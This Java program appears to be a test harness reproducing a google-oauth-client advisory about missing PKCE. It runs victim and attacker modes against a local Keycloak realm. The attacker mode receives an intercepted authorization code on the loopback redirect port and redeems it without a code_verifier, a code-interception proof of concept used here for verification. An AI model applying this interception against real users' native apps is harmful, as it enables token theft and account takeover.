// Native (public) OAuth Client of case GHSA-f263-c949-w85g: google-oauth-client, authorization code flow with a loopback
// redirect URI (RFC 8252). The same source is compiled against google-oauth-client 1.30.6 (no PKCE) and 1.31.0 (PKCE);
// enablePKCE() is called through reflection, so that the calls are identical in the two builds.
// Modes:  victim    prints the authorization URL, receives the callback on 127.0.0.1:11254 and redeems the code
//                   (with its code_verifier when the library has PKCE);
//         url       prints the authorization URL and exits (the attacker's browser flow starts here);
//         attacker  receives the callback on 127.0.0.1:11254 and redeems the code WITHOUT code_verifier.
// Token requests go through the MSC Logger Client listener (127.0.0.1:11251). Only status lines are printed.
import com.google.api.client.auth.oauth2.AuthorizationCodeFlow;
import com.google.api.client.auth.oauth2.AuthorizationCodeRequestUrl;
import com.google.api.client.auth.oauth2.AuthorizationCodeTokenRequest;
import com.google.api.client.auth.oauth2.BearerToken;
import com.google.api.client.auth.oauth2.ClientParametersAuthentication;
import com.google.api.client.auth.oauth2.TokenResponse;
import com.google.api.client.http.GenericUrl;
import com.google.api.client.http.HttpTransport;
import com.google.api.client.http.javanet.NetHttpTransport;
import com.google.api.client.json.JsonFactory;
import com.google.api.client.json.jackson2.JacksonFactory;
import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;
import java.net.InetSocketAddress;
import java.net.Proxy;
import java.net.URLDecoder;
import java.nio.charset.StandardCharsets;
import java.util.Arrays;
import java.util.Map;
import java.util.UUID;
import java.util.concurrent.CountDownLatch;

public class NativeApp {
    static final String KC = "http://localhost:11253/realms/msc-rs-statepkce/protocol/openid-connect";
    static final String CLIENT = "native-app";
    static final String REDIRECT = "http://localhost:11254/cb";

    public static void main(String[] args) throws Exception {
        String mode = args[0];
        HttpTransport transport = new NetHttpTransport.Builder()
                .setProxy(new Proxy(Proxy.Type.HTTP, new InetSocketAddress("127.0.0.1", 11251))).build();
        JsonFactory json = JacksonFactory.getDefaultInstance();
        AuthorizationCodeFlow.Builder b = new AuthorizationCodeFlow.Builder(BearerToken.authorizationHeaderAccessMethod(),
                transport, json, new GenericUrl(KC + "/token"), new ClientParametersAuthentication(CLIENT, null), CLIENT, KC + "/auth")
                .setScopes(Arrays.asList("openid"));
        boolean hasPkce;
        try {
            b.getClass().getMethod("enablePKCE").invoke(b);
            hasPkce = true;
        } catch (NoSuchMethodException e) {
            hasPkce = false;
        }
        final boolean pkce = hasPkce;
        AuthorizationCodeFlow flow = b.build();
        String state = "st-" + UUID.randomUUID();
        if (mode.equals("url")) {
            AuthorizationCodeRequestUrl url = flow.newAuthorizationUrl().setRedirectUri(REDIRECT).setState(state);
            url.set("nonce", "n-" + UUID.randomUUID());   // the application's own choice (OIDC nonce), not a function of the library under test
            System.out.println("URL " + url.build());
            System.out.println("PKCE " + pkce);
            return;
        }
        CountDownLatch done = new CountDownLatch(1);
        HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 11254), 0);
        server.createContext("/cb", (HttpExchange ex) -> {
            try {
                Map<String, String> q = parse(ex.getRequestURI().getRawQuery());
                String code = q.get("code");
                String body;
                if (code == null) {
                    System.out.println("callback without code");
                    body = "no code";
                } else if (mode.equals("victim")) {
                    TokenResponse tr = flow.newTokenRequest(code).setRedirectUri(REDIRECT).execute();
                    System.out.println("victim token request status ok, access_token " + (tr.getAccessToken() != null ? "present" : "absent") + ", pkce " + pkce);
                    body = "victim done";
                } else {
                    try {
                        TokenResponse tr = new AuthorizationCodeTokenRequest(transport, json, new GenericUrl(KC + "/token"), code)
                                .setRedirectUri(REDIRECT).setClientAuthentication(new ClientParametersAuthentication(CLIENT, null)).execute();
                        System.out.println("attacker token request accepted, access_token " + (tr.getAccessToken() != null ? "present" : "absent"));
                    } catch (com.google.api.client.http.HttpResponseException e) {
                        System.out.println("attacker token request refused, HTTP " + e.getStatusCode());
                    }
                    body = "attacker done";
                }
                byte[] out = body.getBytes(StandardCharsets.UTF_8);
                ex.sendResponseHeaders(200, out.length);
                ex.getResponseBody().write(out);
                ex.close();
            } catch (Throwable e) {
                System.out.println("exception " + e.getClass().getName() + " " + e.getMessage());
                ex.sendResponseHeaders(500, -1);
                ex.close();
            } finally {
                done.countDown();
            }
        });
        server.start();
        if (mode.equals("victim")) {
            AuthorizationCodeRequestUrl url = flow.newAuthorizationUrl().setRedirectUri(REDIRECT).setState(state);
            url.set("nonce", "n-" + UUID.randomUUID());   // the application's own choice (OIDC nonce), not a function of the library under test
            System.out.println("URL " + url.build());
            System.out.println("PKCE " + pkce);
        } else {
            System.out.println("listening " + mode);
        }
        System.out.flush();
        done.await();
        Thread.sleep(300);
        server.stop(0);
        System.exit(0);
    }

    static Map<String, String> parse(String raw) throws Exception {
        java.util.HashMap<String, String> m = new java.util.HashMap<>();
        if (raw == null) return m;
        for (String kv : raw.split("&")) {
            int i = kv.indexOf('=');
            if (i > 0) m.put(URLDecoder.decode(kv.substring(0, i), "UTF-8"), URLDecoder.decode(kv.substring(i + 1), "UTF-8"));
        }
        return m;
    }
}
